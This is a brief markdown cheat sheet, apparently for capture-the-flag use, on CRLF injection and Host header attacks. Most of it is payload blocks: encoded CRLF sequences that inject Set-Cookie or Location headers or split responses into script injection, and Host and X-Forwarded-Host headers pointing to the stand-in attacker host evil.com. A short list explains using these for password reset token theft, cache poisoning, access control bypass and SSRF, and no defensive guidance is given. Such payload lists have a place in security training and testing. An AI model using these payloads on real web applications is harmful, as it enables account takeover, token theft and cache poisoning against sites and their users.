# CRLF Injection and Host Header Attack Guide

## CRLF Injection

### Overview
CRLF (\r\n) injection allows inserting HTTP headers or splitting responses by injecting carriage return and line feed characters.

### Payloads
```
# Header injection
%0d%0aInjected-Header:value
%0d%0aSet-Cookie:admin=true
%0d%0aLocation:https://evil.com

# Response splitting (XSS via header)
%0d%0a%0d%0a<script>alert(1)</script>

# Double encoding
%250d%250a

# Unicode
%E5%98%8A%E5%98%8D
```

### Common Injection Points
- URL parameters reflected in headers (Location, Set-Cookie)
- User-Agent or Referer reflected in logs
- Email headers (To, Subject, CC)

## Host Header Attacks

### Overview
Host header manipulation can bypass access controls, poison caches, or steal reset tokens.

### Payloads
```
# Direct manipulation
Host: evil.com

# Multiple Host headers
Host: target.com
Host: evil.com

# X-Forwarded-Host
X-Forwarded-Host: evil.com

# Host override
X-Host: evil.com
X-Forwarded-Server: evil.com

# Port-based
Host: target.com:evil.com
Host: target.com:@evil.com

# Absolute URL
GET https://evil.com/ HTTP/1.1
Host: target.com
```

### Exploitation
1. **Password reset poisoning**: Change Host header → reset link goes to attacker
2. **Cache poisoning**: Inject Host → cached page serves attacker content
3. **Access control bypass**: Internal host check bypassed with header
4. **SSRF via Host**: Application uses Host header for internal requests

## CTF Tips
- Try CRLF in any parameter reflected in response headers
- Password reset + Host header = token stealing
- Cache poisoning can expose admin pages
